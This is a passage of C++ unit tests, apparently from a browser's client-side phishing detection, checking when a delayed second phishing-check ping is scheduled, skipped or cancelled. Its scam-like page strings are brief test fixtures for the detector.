  EXPECT_FALSE(host_->is_csd_running());
}

#if !BUILDFLAG(IS_IOS)
TEST_F(ClientSideDetectionHostBaseTest,
       ForceRequest_SendsImmediateFirstPingAndDelayedSecondPingWhenEnabled) {
  base::test::ScopedFeatureList scoped_feature_list;
  scoped_feature_list.InitAndEnableFeature(
      kClientSideDetectionSecondForceRequestWithDelay);

  GURL url("https://example.com/");
  MockClientSideDetectionServiceBase mock_csd_service;
  host_ = std::make_unique<TestClientSideDetectionHostBase>(
      cache_manager_.get(), &prefs_, /*history_service=*/nullptr,
      mock_csd_service.GetWeakPtr(), /*is_off_the_record=*/false);
  host_->set_current_url(url);

  std::vector<ClientPhishingRequest> sent_requests;
  EXPECT_CALL(mock_csd_service, SendClientReportPhishingRequest(_, _, _))
      .WillRepeatedly([&](std::unique_ptr<ClientPhishingRequest> verdict,
                          ClientSideDetectionServiceBase::
                              ClientReportPhishingRequestCallback callback,
                          const std::string& access_token) {
        ClientSideDetectionType request_type =
            verdict->client_side_detection_type();
        sent_requests.push_back(*verdict);
        host_->CallMaybeShowPhishingWarning(
            /*is_from_cache=*/false, request_type,
            /*did_match_high_confidence_allowlist=*/false, url,
            /*is_phishing=*/false, net::HTTP_OK,
            IntelligentScanVerdict::INTELLIGENT_SCAN_VERDICT_SAFE);
      });

  base::HistogramTester histograms;
  auto verdict1 = std::make_unique<ClientPhishingRequest>();
  verdict1->set_url(url.spec());
  verdict1->set_client_side_detection_type(FORCE_REQUEST);
  verdict1->set_report_type(ClientPhishingRequest::FULL_REPORT);

  // 1st ping is sent immediately at t = 0 ms, and safe verdict schedules 2nd
  // ping.
  host_->SendRequest(std::move(verdict1), "token",
                     /*did_match_high_confidence_allowlist=*/false,
                     /*is_invalid_ip=*/false);
  ASSERT_EQ(sent_requests.size(), 1u);
  EXPECT_EQ(host_->preclassification_count_, 0);
  EXPECT_THAT(
      sent_requests[0].population().finch_active_groups(),
      ::testing::AllOf(
          ::testing::Contains("ClientSideDetectionSecondForceRequestWithDelay."
                              "Enabled.2000.SkipUnchanged"),
          ::testing::Contains("ClientSideDetectionSecondForceRequestWithDelay."
                              "Enabled.2000.SkipUnchanged.FirstPing")));
  histograms.ExpectUniqueSample("SBClientPhishing.ForceRequest.PingOrder",
                                ForceRequestPingOrder::kFirstPing, 1);
  histograms.ExpectUniqueSample(
      "SBClientPhishing.ForceRequest.DelayedPingEvent",
      DelayedForceRequestPingEvent::kScheduled, 1);

  // At 1999 ms, the 2nd preclassification has not started yet.
  task_environment_.FastForwardBy(base::Milliseconds(1999));
  EXPECT_EQ(host_->preclassification_count_, 0);

  // At 2000 ms, the timer triggers MaybeStartPreClassification(FORCE_REQUEST).
  task_environment_.FastForwardBy(base::Milliseconds(1));
  EXPECT_EQ(host_->preclassification_count_, 1);
  EXPECT_EQ(host_->last_preclassification_request_type_, FORCE_REQUEST);
  histograms.ExpectBucketCount("SBClientPhishing.ForceRequest.DelayedPingEvent",
                               DelayedForceRequestPingEvent::kStarted, 1);

  // When the 2nd FORCE_REQUEST completes and sends its ping, it is tagged with
  // .SecondPing and kSecondPing.
  auto verdict2 = std::make_unique<ClientPhishingRequest>();
  verdict2->set_url(url.spec());
  verdict2->set_client_side_detection_type(FORCE_REQUEST);
  verdict2->set_report_type(ClientPhishingRequest::FULL_REPORT);
  host_->SendRequest(std::move(verdict2), "token",
                     /*did_match_high_confidence_allowlist=*/false,
                     /*is_invalid_ip=*/false);
  ASSERT_EQ(sent_requests.size(), 2u);
  EXPECT_THAT(
      sent_requests[1].population().finch_active_groups(),
      ::testing::AllOf(
          ::testing::Contains("ClientSideDetectionSecondForceRequestWithDelay."
                              "Enabled.2000.SkipUnchanged"),
          ::testing::Contains("ClientSideDetectionSecondForceRequestWithDelay."
                              "Enabled.2000.SkipUnchanged.SecondPing")));
  histograms.ExpectBucketCount("SBClientPhishing.ForceRequest.PingOrder",
                               ForceRequestPingOrder::kFirstPing, 1);
  histograms.ExpectBucketCount("SBClientPhishing.ForceRequest.PingOrder",
                               ForceRequestPingOrder::kSecondPing, 1);
  histograms.ExpectTotalCount("SBClientPhishing.ForceRequest.PingOrder", 2);
  histograms.ExpectBucketCount("SBClientPhishing.ForceRequest.DelayedPingEvent",
                               DelayedForceRequestPingEvent::kScheduled, 1);
  histograms.ExpectBucketCount("SBClientPhishing.ForceRequest.DelayedPingEvent",
                               DelayedForceRequestPingEvent::kStarted, 1);
  histograms.ExpectBucketCount("SBClientPhishing.ForceRequest.DelayedPingEvent",
                               DelayedForceRequestPingEvent::kSent, 1);
  histograms.ExpectTotalCount("SBClientPhishing.ForceRequest.DelayedPingEvent",
                              3);

  // Advancing another 2000 ms must not trigger a 3rd preclassification.
  task_environment_.FastForwardBy(base::Milliseconds(2000));
  EXPECT_EQ(host_->preclassification_count_, 1);
}

TEST_F(ClientSideDetectionHostBaseTest,
       ForceRequest_UsesConfiguredRequestDelayMsParamForSecondPing) {
  base::test::ScopedFeatureList scoped_feature_list;
  scoped_feature_list.InitAndEnableFeatureWithParameters(
      kClientSideDetectionSecondForceRequestWithDelay,
      {{"RequestDelayMs", "500"}});

  GURL url("https://example.com/");
  MockClientSideDetectionServiceBase mock_csd_service;
  host_ = std::make_unique<TestClientSideDetectionHostBase>(
      cache_manager_.get(), &prefs_, /*history_service=*/nullptr,
      mock_csd_service.GetWeakPtr(), /*is_off_the_record=*/false);
  host_->set_current_url(url);

  std::vector<ClientPhishingRequest> sent_requests;
  EXPECT_CALL(mock_csd_service, SendClientReportPhishingRequest(_, _, _))
      .WillRepeatedly([&](std::unique_ptr<ClientPhishingRequest> verdict,
                          ClientSideDetectionServiceBase::
                              ClientReportPhishingRequestCallback callback,
                          const std::string& access_token) {
        ClientSideDetectionType request_type =
            verdict->client_side_detection_type();
        sent_requests.push_back(*verdict);
        host_->CallMaybeShowPhishingWarning(
            /*is_from_cache=*/false, request_type,
            /*did_match_high_confidence_allowlist=*/false, url,
            /*is_phishing=*/false, net::HTTP_OK,
            IntelligentScanVerdict::INTELLIGENT_SCAN_VERDICT_SAFE);
      });

  auto verdict1 = std::make_unique<ClientPhishingRequest>();
  verdict1->set_url(url.spec());
  verdict1->set_client_side_detection_type(FORCE_REQUEST);

  host_->SendRequest(std::move(verdict1), "token",
                     /*did_match_high_confidence_allowlist=*/false,
                     /*is_invalid_ip=*/false);
  ASSERT_EQ(sent_requests.size(), 1u);
  EXPECT_THAT(sent_requests[0].population().finch_active_groups(),
              ::testing::Contains("ClientSideDetectionSecondForceRequestWithDel"
                                  "ay.Enabled.500.SkipUnchanged.FirstPing"));

  task_environment_.FastForwardBy(base::Milliseconds(499));
  EXPECT_EQ(host_->preclassification_count_, 0);

  task_environment_.FastForwardBy(base::Milliseconds(1));
  EXPECT_EQ(host_->preclassification_count_, 1);

  auto verdict2 = std::make_unique<ClientPhishingRequest>();
  verdict2->set_url(url.spec());
  verdict2->set_client_side_detection_type(FORCE_REQUEST);
  host_->SendRequest(std::move(verdict2), "token",
                     /*did_match_high_confidence_allowlist=*/false,
                     /*is_invalid_ip=*/false);
  ASSERT_EQ(sent_requests.size(), 2u);
  EXPECT_THAT(sent_requests[1].population().finch_active_groups(),
              ::testing::Contains("ClientSideDetectionSecondForceRequestWithDel"
                                  "ay.Enabled.500.SkipUnchanged.SecondPing"));
}

TEST_F(ClientSideDetectionHostBaseTest,
       ForceRequest_SendsOnlyOnePingWhenFeatureDisabled) {
  base::test::ScopedFeatureList scoped_feature_list;
  scoped_feature_list.InitAndDisableFeature(
      kClientSideDetectionSecondForceRequestWithDelay);

  GURL url("https://example.com/");
  MockClientSideDetectionServiceBase mock_csd_service;
  host_ = std::make_unique<TestClientSideDetectionHostBase>(
      cache_manager_.get(), &prefs_, /*history_service=*/nullptr,
      mock_csd_service.GetWeakPtr(), /*is_off_the_record=*/false);
  host_->set_current_url(url);

  std::vector<ClientPhishingRequest> sent_requests;
  EXPECT_CALL(mock_csd_service, SendClientReportPhishingRequest(_, _, _))
      .WillRepeatedly([&](std::unique_ptr<ClientPhishingRequest> verdict,
                          ClientSideDetectionServiceBase::
                              ClientReportPhishingRequestCallback callback,
                          const std::string& access_token) {
        sent_requests.push_back(*verdict);
        host_->CallMaybeShowPhishingWarning(
            /*is_from_cache=*/false, verdict->client_side_detection_type(),
            /*did_match_high_confidence_allowlist=*/false, url,
            /*is_phishing=*/false, net::HTTP_OK,
            IntelligentScanVerdict::INTELLIGENT_SCAN_VERDICT_SAFE);
      });

  base::HistogramTester histograms;
  auto verdict = std::make_unique<ClientPhishingRequest>();
  verdict->set_url(url.spec());
  verdict->set_client_side_detection_type(FORCE_REQUEST);

  host_->SendRequest(std::move(verdict), "token",
                     /*did_match_high_confidence_allowlist=*/false,
                     /*is_invalid_ip=*/false);
  ASSERT_EQ(sent_requests.size(), 1u);
  EXPECT_THAT(sent_requests[0].population().finch_active_groups(),
              ::testing::Contains(
                  "ClientSideDetectionSecondForceRequestWithDelay.Control"));
  histograms.ExpectUniqueSample("SBClientPhishing.ForceRequest.PingOrder",
                                ForceRequestPingOrder::kFirstPing, 1);
  histograms.ExpectTotalCount("SBClientPhishing.ForceRequest.DelayedPingEvent",
                              0);

  task_environment_.FastForwardBy(base::Milliseconds(2000));
  EXPECT_EQ(host_->preclassification_count_, 0);
}

TEST_F(ClientSideDetectionHostBaseTest,
       NonForceRequestOrUnsafeVerdict_DoesNotScheduleSecondPing) {
  base::test::ScopedFeatureList scoped_feature_list;
  scoped_feature_list.InitAndEnableFeature(
      kClientSideDetectionSecondForceRequestWithDelay);

  GURL url("https://example.com/");
  MockClientSideDetectionServiceBase mock_csd_service;
  host_ = std::make_unique<TestClientSideDetectionHostBase>(
      cache_manager_.get(), &prefs_, /*history_service=*/nullptr,
      mock_csd_service.GetWeakPtr(), /*is_off_the_record=*/false);
  host_->set_current_url(url);

  base::HistogramTester histograms;

  // Non-FORCE_REQUEST with safe verdict does not schedule second request.
  host_->CallMaybeShowPhishingWarning(
      /*is_from_cache=*/false, KEYBOARD_LOCK_REQUESTED,
      /*did_match_high_confidence_allowlist=*/false, url,
      /*is_phishing=*/false, net::HTTP_OK,
      IntelligentScanVerdict::INTELLIGENT_SCAN_VERDICT_SAFE);

  // FORCE_REQUEST with phishy = true does not schedule second request.
  EXPECT_CALL(*host_,
              ShowBlockingPage(url, FORCE_REQUEST, testing::Eq(std::nullopt), _,
                               true, false))
      .Times(1);
  host_->CallMaybeShowPhishingWarning(
      /*is_from_cache=*/false, FORCE_REQUEST,
      /*did_match_high_confidence_allowlist=*/false, url,
      /*is_phishing=*/true, net::HTTP_OK,
      IntelligentScanVerdict::INTELLIGENT_SCAN_VERDICT_SAFE);

  // FORCE_REQUEST without INTELLIGENT_SCAN_VERDICT_SAFE does not schedule
  // second request.
  host_->CallMaybeShowPhishingWarning(
      /*is_from_cache=*/false, FORCE_REQUEST,
      /*did_match_high_confidence_allowlist=*/false, url,
      /*is_phishing=*/false, net::HTTP_OK,
      IntelligentScanVerdict::INTELLIGENT_SCAN_VERDICT_UNSPECIFIED);

  histograms.ExpectTotalCount("SBClientPhishing.ForceRequest.DelayedPingEvent",
                              0);
  task_environment_.FastForwardBy(base::Milliseconds(2000));
  EXPECT_EQ(host_->preclassification_count_, 0);
}

TEST_F(ClientSideDetectionHostBaseTest,
       ForceRequest_SecondPingCancelledByNavigationDuringDelay) {
  base::test::ScopedFeatureList scoped_feature_list;
  scoped_feature_list.InitAndEnableFeature(
      kClientSideDetectionSecondForceRequestWithDelay);

  GURL url("https://example.com/");
  MockClientSideDetectionServiceBase mock_csd_service;
  host_ = std::make_unique<TestClientSideDetectionHostBase>(
      cache_manager_.get(), &prefs_, /*history_service=*/nullptr,
      mock_csd_service.GetWeakPtr(), /*is_off_the_record=*/false);
  host_->set_current_url(url);

  base::HistogramTester histograms;
  host_->CallMaybeShowPhishingWarning(
      /*is_from_cache=*/false, FORCE_REQUEST,
      /*did_match_high_confidence_allowlist=*/false, url,
      /*is_phishing=*/false, net::HTTP_OK,
      IntelligentScanVerdict::INTELLIGENT_SCAN_VERDICT_SAFE);
  histograms.ExpectBucketCount("SBClientPhishing.ForceRequest.DelayedPingEvent",
                               DelayedForceRequestPingEvent::kScheduled, 1);

  // Navigation occurs at 500 ms before the 2000 ms timer fires.
  task_environment_.FastForwardBy(base::Milliseconds(500));
  host_->CancelPendingRequests();
  histograms.ExpectBucketCount("SBClientPhishing.ForceRequest.DelayedPingEvent",
                               DelayedForceRequestPingEvent::kCancelled, 1);

  // Advancing past 2000 ms must not start the 2nd preclassification.
  task_environment_.FastForwardBy(base::Milliseconds(2000));
  EXPECT_EQ(host_->preclassification_count_, 0);
  histograms.ExpectTotalCount("SBClientPhishing.ForceRequest.DelayedPingEvent",
                              2);

  // After navigation resets state in CancelPendingRequests(), a new safe
  // FORCE_REQUEST verdict on the next page schedules a delayed ping again.
  host_->CallMaybeShowPhishingWarning(
      /*is_from_cache=*/false, FORCE_REQUEST,
      /*did_match_high_confidence_allowlist=*/false,
      GURL("https://example2.com/"),
      /*is_phishing=*/false, net::HTTP_OK,
      IntelligentScanVerdict::INTELLIGENT_SCAN_VERDICT_SAFE);
  histograms.ExpectBucketCount("SBClientPhishing.ForceRequest.DelayedPingEvent",
                               DelayedForceRequestPingEvent::kScheduled, 2);
}

TEST_F(ClientSideDetectionHostBaseTest,
       ForceRequest_SkipsSecondPingWhenInnerTextIsUnchanged) {
  base::test::ScopedFeatureList scoped_feature_list;
  scoped_feature_list.InitAndEnableFeatureWithParameters(
      kClientSideDetectionSecondForceRequestWithDelay,
      {{"RequestDelayMs", "2000"}, {"SkipIfInnerTextUnchanged", "true"}});

  GURL url("https://example.com/");
  MockClientSideDetectionServiceBase mock_csd_service;
  MockIntelligentScanDelegate mock_delegate;
  host_ = std::make_unique<TestClientSideDetectionHostBase>(
      cache_manager_.get(), &prefs_, /*history_service=*/nullptr,
      mock_csd_service.GetWeakPtr(), /*is_off_the_record=*/false,
      &mock_delegate);
  host_->set_current_url(url);

  const std::string page_text =
      "Welcome to Example Bank. Review your recent transactions below.";

  // Capture first ping inner text via OnInnerTextComplete.
  EXPECT_CALL(mock_delegate, StartIntelligentScan(page_text, url.spec(), _, _))
      .WillOnce(Return(base::UnguessableToken::Create()));
  auto verdict1 = std::make_unique<ClientPhishingRequest>();
  verdict1->set_url(url.spec());
  verdict1->set_client_side_detection_type(FORCE_REQUEST);
  host_->OnInnerTextComplete(std::move(verdict1),
                             /*did_match_high_confidence_allowlist=*/false,
                             /*is_invalid_ip=*/false, page_text);

  base::HistogramTester histograms;
  host_->CallMaybeShowPhishingWarning(
      /*is_from_cache=*/false, FORCE_REQUEST,
      /*did_match_high_confidence_allowlist=*/false, url,
      /*is_phishing=*/false, net::HTTP_OK,
      IntelligentScanVerdict::INTELLIGENT_SCAN_VERDICT_SAFE);
  histograms.ExpectBucketCount("SBClientPhishing.ForceRequest.DelayedPingEvent",
                               DelayedForceRequestPingEvent::kScheduled, 1);

  EXPECT_CALL(*host_,
              GetInnerText(_, InnerTextPurpose::kSecondForceRequestComparison))
      .WillOnce([&](HostInnerTextCallback callback, InnerTextPurpose) {
        std::move(callback).Run(page_text);
      });

  task_environment_.FastForwardBy(base::Milliseconds(2000));

  EXPECT_EQ(host_->preclassification_count_, 0);
  histograms.ExpectBucketCount(
      "SBClientPhishing.ForceRequest.DelayedPingEvent",
      DelayedForceRequestPingEvent::kSkippedInnerTextUnchanged, 1);
  histograms.ExpectBucketCount("SBClientPhishing.ForceRequest.DelayedPingEvent",
                               DelayedForceRequestPingEvent::kStarted, 0);
  histograms.ExpectUniqueSample(
      "SBClientPhishing.ForceRequest.SecondPingInnerTextChanged", false, 1);
}

TEST_F(ClientSideDetectionHostBaseTest,
       ForceRequest_StartsSecondPingWhenInnerTextChanges) {
  base::test::ScopedFeatureList scoped_feature_list;
  scoped_feature_list.InitAndEnableFeatureWithParameters(
      kClientSideDetectionSecondForceRequestWithDelay,
      {{"RequestDelayMs", "2000"}, {"SkipIfInnerTextUnchanged", "true"}});

  GURL url("https://example.com/");
  MockClientSideDetectionServiceBase mock_csd_service;
  MockIntelligentScanDelegate mock_delegate;
  host_ = std::make_unique<TestClientSideDetectionHostBase>(
      cache_manager_.get(), &prefs_, /*history_service=*/nullptr,
      mock_csd_service.GetWeakPtr(), /*is_off_the_record=*/false,
      &mock_delegate);
  host_->set_current_url(url);

  const std::string first_text = "Loading your account dashboard please wait";
  const std::string second_text =
      "URGENT SECURITY ALERT: Your device is locked. Call support immediately.";

  EXPECT_CALL(mock_delegate, StartIntelligentScan(first_text, url.spec(), _, _))
      .WillOnce(Return(base::UnguessableToken::Create()));
  auto verdict1 = std::make_unique<ClientPhishingRequest>();
  verdict1->set_url(url.spec());
  verdict1->set_client_side_detection_type(FORCE_REQUEST);
  host_->OnInnerTextComplete(std::move(verdict1),
                             /*did_match_high_confidence_allowlist=*/false,
                             /*is_invalid_ip=*/false, first_text);

  base::HistogramTester histograms;
  host_->CallMaybeShowPhishingWarning(
      /*is_from_cache=*/false, FORCE_REQUEST,
      /*did_match_high_confidence_allowlist=*/false, url,
      /*is_phishing=*/false, net::HTTP_OK,
      IntelligentScanVerdict::INTELLIGENT_SCAN_VERDICT_SAFE);

  EXPECT_CALL(*host_,
              GetInnerText(_, InnerTextPurpose::kSecondForceRequestComparison))
      .WillOnce([&](HostInnerTextCallback callback, InnerTextPurpose) {
        std::move(callback).Run(second_text);
      });

  task_environment_.FastForwardBy(base::Milliseconds(2000));

  EXPECT_EQ(host_->preclassification_count_, 1);
  EXPECT_EQ(host_->last_preclassification_request_type_, FORCE_REQUEST);
  histograms.ExpectBucketCount("SBClientPhishing.ForceRequest.DelayedPingEvent",
                               DelayedForceRequestPingEvent::kStarted, 1);
  histograms.ExpectBucketCount(
      "SBClientPhishing.ForceRequest.DelayedPingEvent",
      DelayedForceRequestPingEvent::kSkippedInnerTextUnchanged, 0);
  histograms.ExpectUniqueSample(
      "SBClientPhishing.ForceRequest.SecondPingInnerTextChanged", true, 1);

  // Intelligent scan on the second ping extracts fresh inner text with
  // `kIntelligentScan` purpose.
  EXPECT_CALL(mock_delegate, ShouldRequestIntelligentScan(_))
      .WillOnce(Return(true));
  EXPECT_CALL(mock_delegate, GetIntelligentScanModelType(true))
      .WillOnce(Return(IntelligentScanDelegate::ModelType::kServerSide));
  EXPECT_CALL(mock_delegate, IsAtIntelligentScanQuota())
      .WillOnce(Return(false));
  EXPECT_CALL(*host_, GetInnerText(_, InnerTextPurpose::kIntelligentScan))
      .WillOnce([&](HostInnerTextCallback callback, InnerTextPurpose) {
        std::move(callback).Run(second_text);
      });
  EXPECT_CALL(mock_delegate,
              StartIntelligentScan(second_text, url.spec(), _, _))
      .WillOnce(Return(base::UnguessableToken::Create()));

  auto verdict2 = std::make_unique<ClientPhishingRequest>();
  verdict2->set_url(url.spec());
  verdict2->set_client_side_detection_type(FORCE_REQUEST);
  host_->MaybeStartIntelligentScanForScamDetection(
      std::move(verdict2), /*did_match_high_confidence_allowlist=*/false,
      /*is_invalid_ip=*/false);
}

TEST_F(ClientSideDetectionHostBaseTest,
       ForceRequest_SkipIfInnerTextUnchangedDisabledStartsImmediately) {
  base::test::ScopedFeatureList scoped_feature_list;
  scoped_feature_list.InitAndEnableFeatureWithParameters(
      kClientSideDetectionSecondForceRequestWithDelay,
      {{"RequestDelayMs", "2000"}, {"SkipIfInnerTextUnchanged", "false"}});

  GURL url("https://example.com/");
  MockClientSideDetectionServiceBase mock_csd_service;
  MockIntelligentScanDelegate mock_delegate;
  host_ = std::make_unique<TestClientSideDetectionHostBase>(
      cache_manager_.get(), &prefs_, /*history_service=*/nullptr,
      mock_csd_service.GetWeakPtr(), /*is_off_the_record=*/false,
      &mock_delegate);
  host_->set_current_url(url);

  const std::string page_text = "Unchanged page inner text content";
  EXPECT_CALL(mock_delegate, StartIntelligentScan(page_text, url.spec(), _, _))
      .WillOnce(Return(base::UnguessableToken::Create()));
  auto verdict1 = std::make_unique<ClientPhishingRequest>();
  verdict1->set_url(url.spec());
  verdict1->set_client_side_detection_type(FORCE_REQUEST);
  host_->OnInnerTextComplete(std::move(verdict1),
                             /*did_match_high_confidence_allowlist=*/false,
                             /*is_invalid_ip=*/false, page_text);

  base::HistogramTester histograms;
  host_->CallMaybeShowPhishingWarning(
      /*is_from_cache=*/false, FORCE_REQUEST,
      /*did_match_high_confidence_allowlist=*/false, url,
      /*is_phishing=*/false, net::HTTP_OK,
      IntelligentScanVerdict::INTELLIGENT_SCAN_VERDICT_SAFE);

  EXPECT_CALL(*host_, GetInnerText(_, _)).Times(0);

  task_environment_.FastForwardBy(base::Milliseconds(2000));

  EXPECT_EQ(host_->preclassification_count_, 1);
  histograms.ExpectTotalCount(
      "SBClientPhishing.ForceRequest.SecondPingInnerTextChanged", 0);
  histograms.ExpectBucketCount("SBClientPhishing.ForceRequest.DelayedPingEvent",
                               DelayedForceRequestPingEvent::kStarted, 1);

  // When SkipIfInnerTextUnchanged is false, the Finch group tag omits
  // `.SkipUnchanged`.
  ClientPhishingRequest request;
  request.set_url(url.spec());
  request.set_client_side_detection_type(FORCE_REQUEST);
  host_->AddMiscellaneousMetadataToClientPhishingRequest(
      &request, /*is_invalid_ip=*/false);
  EXPECT_THAT(
      request.population().finch_active_groups(),
      ::testing::AllOf(
          ::testing::Contains(
              "ClientSideDetectionSecondForceRequestWithDelay.Enabled.2000"),
          ::testing::Contains("ClientSideDetectionSecondForceRequestWithDelay."
                              "Enabled.2000.SecondPing")));
}

TEST_F(ClientSideDetectionHostBaseTest,
       ForceRequest_CancellationWhileAwaitingSecondInnerTextLogsCancelled) {
  base::test::ScopedFeatureList scoped_feature_list;
  scoped_feature_list.InitAndEnableFeatureWithParameters(
      kClientSideDetectionSecondForceRequestWithDelay,
      {{"RequestDelayMs", "2000"}, {"SkipIfInnerTextUnchanged", "true"}});

  GURL url("https://example.com/");
  MockClientSideDetectionServiceBase mock_csd_service;
  MockIntelligentScanDelegate mock_delegate;
  host_ = std::make_unique<TestClientSideDetectionHostBase>(
      cache_manager_.get(), &prefs_, /*history_service=*/nullptr,
      mock_csd_service.GetWeakPtr(), /*is_off_the_record=*/false,
      &mock_delegate);
  host_->set_current_url(url);

  const std::string page_text = "Initial page text content";
  EXPECT_CALL(mock_delegate, StartIntelligentScan(page_text, url.spec(), _, _))
      .WillOnce(Return(base::UnguessableToken::Create()));
  auto verdict1 = std::make_unique<ClientPhishingRequest>();
  verdict1->set_url(url.spec());
  verdict1->set_client_side_detection_type(FORCE_REQUEST);
  host_->OnInnerTextComplete(std::move(verdict1),
                             /*did_match_high_confidence_allowlist=*/false,
                             /*is_invalid_ip=*/false, page_text);

  base::HistogramTester histograms;
  host_->CallMaybeShowPhishingWarning(
      /*is_from_cache=*/false, FORCE_REQUEST,
      /*did_match_high_confidence_allowlist=*/false, url,
      /*is_phishing=*/false, net::HTTP_OK,
      IntelligentScanVerdict::INTELLIGENT_SCAN_VERDICT_SAFE);

  HostInnerTextCallback pending_callback;
  EXPECT_CALL(*host_,
              GetInnerText(_, InnerTextPurpose::kSecondForceRequestComparison))
      .WillOnce([&](HostInnerTextCallback callback, InnerTextPurpose) {
        pending_callback = std::move(callback);
      });

  task_environment_.FastForwardBy(base::Milliseconds(2000));
  ASSERT_TRUE(pending_callback);

  // Navigation cancels the in-flight inner text extraction.
  host_->CancelPendingRequests();
  histograms.ExpectBucketCount("SBClientPhishing.ForceRequest.DelayedPingEvent",
                               DelayedForceRequestPingEvent::kCancelled, 1);

  // Late callback resolution after cancellation must be ignored.
  std::move(pending_callback).Run("Completely different text after navigation");
  EXPECT_EQ(host_->preclassification_count_, 0);
  histograms.ExpectTotalCount(
      "SBClientPhishing.ForceRequest.SecondPingInnerTextChanged", 0);
}

TEST_F(
    ClientSideDetectionHostBaseTest,
    ForceRequest_UrlChangeWhileAwaitingSecondInnerTextLogsSkippedUrlChanged) {
  base::test::ScopedFeatureList scoped_feature_list;
  scoped_feature_list.InitAndEnableFeatureWithParameters(
      kClientSideDetectionSecondForceRequestWithDelay,
      {{"RequestDelayMs", "2000"}, {"SkipIfInnerTextUnchanged", "true"}});

  GURL url("https://example.com/");
  MockClientSideDetectionServiceBase mock_csd_service;
  MockIntelligentScanDelegate mock_delegate;
  host_ = std::make_unique<TestClientSideDetectionHostBase>(
      cache_manager_.get(), &prefs_, /*history_service=*/nullptr,
      mock_csd_service.GetWeakPtr(), /*is_off_the_record=*/false,
      &mock_delegate);
  host_->set_current_url(url);

  const std::string page_text = "Initial page text content";
  EXPECT_CALL(mock_delegate, StartIntelligentScan(page_text, url.spec(), _, _))
      .WillOnce(Return(base::UnguessableToken::Create()));
  auto verdict1 = std::make_unique<ClientPhishingRequest>();
  verdict1->set_url(url.spec());
  verdict1->set_client_side_detection_type(FORCE_REQUEST);
  host_->OnInnerTextComplete(std::move(verdict1),
                             /*did_match_high_confidence_allowlist=*/false,
                             /*is_invalid_ip=*/false, page_text);

  base::HistogramTester histograms;
  host_->CallMaybeShowPhishingWarning(
      /*is_from_cache=*/false, FORCE_REQUEST,
      /*did_match_high_confidence_allowlist=*/false, url,
      /*is_phishing=*/false, net::HTTP_OK,
      IntelligentScanVerdict::INTELLIGENT_SCAN_VERDICT_SAFE);

  HostInnerTextCallback pending_callback;
  EXPECT_CALL(*host_,
              GetInnerText(_, InnerTextPurpose::kSecondForceRequestComparison))
      .WillOnce([&](HostInnerTextCallback callback, InnerTextPurpose) {
        pending_callback = std::move(callback);
      });

  task_environment_.FastForwardBy(base::Milliseconds(2000));
  ASSERT_TRUE(pending_callback);

  // Same-document navigation changes the URL before GetInnerText returns.
  host_->set_current_url_override(GURL("https://example.com/route2"));
  std::move(pending_callback).Run("Completely different text on route 2");

  EXPECT_EQ(host_->preclassification_count_, 0);
  histograms.ExpectBucketCount("SBClientPhishing.ForceRequest.DelayedPingEvent",
                               DelayedForceRequestPingEvent::kSkippedUrlChanged,
                               1);
  histograms.ExpectTotalCount(
      "SBClientPhishing.ForceRequest.SecondPingInnerTextChanged", 0);
}

TEST_F(ClientSideDetectionHostBaseTest,
       ForceRequest_SecondPingComparisonIgnoresPageTitleChanges) {
  base::test::ScopedFeatureList scoped_feature_list;
  scoped_feature_list.InitWithFeaturesAndParameters(
      {{kClientSideDetectionSecondForceRequestWithDelay,
        {{"RequestDelayMs", "2000"}, {"SkipIfInnerTextUnchanged", "true"}}},
       {kClientSideDetectionIncludeTitleInInnerText, {}}},
      {});

  GURL url("https://example.com/");
  MockClientSideDetectionServiceBase mock_csd_service;
  MockIntelligentScanDelegate mock_delegate;
  host_ = std::make_unique<TestClientSideDetectionHostBase>(
      cache_manager_.get(), &prefs_, /*history_service=*/nullptr,
      mock_csd_service.GetWeakPtr(), /*is_off_the_record=*/false,
      &mock_delegate);
  host_->set_current_url(url);
  host_->set_page_title("Safe Initial Title");

  const std::string body_text = "Short body text";
  EXPECT_CALL(mock_delegate,
              StartIntelligentScan("Safe Initial Title\nShort body text",
                                   url.spec(), _, _))
      .WillOnce(Return(base::UnguessableToken::Create()));
  auto verdict1 = std::make_unique<ClientPhishingRequest>();
  verdict1->set_url(url.spec());
  verdict1->set_client_side_detection_type(FORCE_REQUEST);
  host_->OnInnerTextComplete(std::move(verdict1),
                             /*did_match_high_confidence_allowlist=*/false,
                             /*is_invalid_ip=*/false, body_text);

  base::HistogramTester histograms;
  host_->CallMaybeShowPhishingWarning(
      /*is_from_cache=*/false, FORCE_REQUEST,
      /*did_match_high_confidence_allowlist=*/false, url,
      /*is_phishing=*/false, net::HTTP_OK,
      IntelligentScanVerdict::INTELLIGENT_SCAN_VERDICT_SAFE);

  // Only the page title changes while the body text stays identical; the second
  // ping should be skipped because the page title is excluded from the hash.
  host_->set_page_title("URGENT VIRUS WARNING CALL SUPPORT NOW");
  EXPECT_CALL(*host_,
              GetInnerText(_, InnerTextPurpose::kSecondForceRequestComparison))
      .WillOnce([&](HostInnerTextCallback callback, InnerTextPurpose) {
        std::move(callback).Run(body_text);
      });

  task_environment_.FastForwardBy(base::Milliseconds(2000));

  EXPECT_EQ(host_->preclassification_count_, 0);
  histograms.ExpectBucketCount(
      "SBClientPhishing.ForceRequest.DelayedPingEvent",
      DelayedForceRequestPingEvent::kSkippedInnerTextUnchanged, 1);
  histograms.ExpectUniqueSample(
      "SBClientPhishing.ForceRequest.SecondPingInnerTextChanged", false, 1);
  // Title-size histogram must not be logged by the comparison check.
  histograms.ExpectTotalCount("SBClientPhishing.IntelligentScanPageTitleSize",
                              0);
}

TEST_F(ClientSideDetectionHostBaseTest,
       ForceRequest_ShortFirstInnerTextFailsOpenAndStartsSecondPing) {
  base::test::ScopedFeatureList scoped_feature_list;
  scoped_feature_list.InitAndEnableFeatureWithParameters(
      kClientSideDetectionSecondForceRequestWithDelay,
      {{"RequestDelayMs", "2000"}, {"SkipIfInnerTextUnchanged", "true"}});

  GURL url("https://example.com/");
  MockClientSideDetectionServiceBase mock_csd_service;
  MockIntelligentScanDelegate mock_delegate;
  host_ = std::make_unique<TestClientSideDetectionHostBase>(
      cache_manager_.get(), &prefs_, /*history_service=*/nullptr,
      mock_csd_service.GetWeakPtr(), /*is_off_the_record=*/false,
      &mock_delegate);
  host_->set_current_url(url);

  // First ping inner text is at or below `kInnerTextMinThresholdBytes` (5
  // bytes), e.g. a visual-only multimodal page or loading shell.
  auto verdict1 = std::make_unique<ClientPhishingRequest>();
  verdict1->set_url(url.spec());
  verdict1->set_client_side_detection_type(FORCE_REQUEST);
  host_->OnInnerTextComplete(std::move(verdict1),
                             /*did_match_high_confidence_allowlist=*/false,
                             /*is_invalid_ip=*/false, /*inner_text=*/"12345");

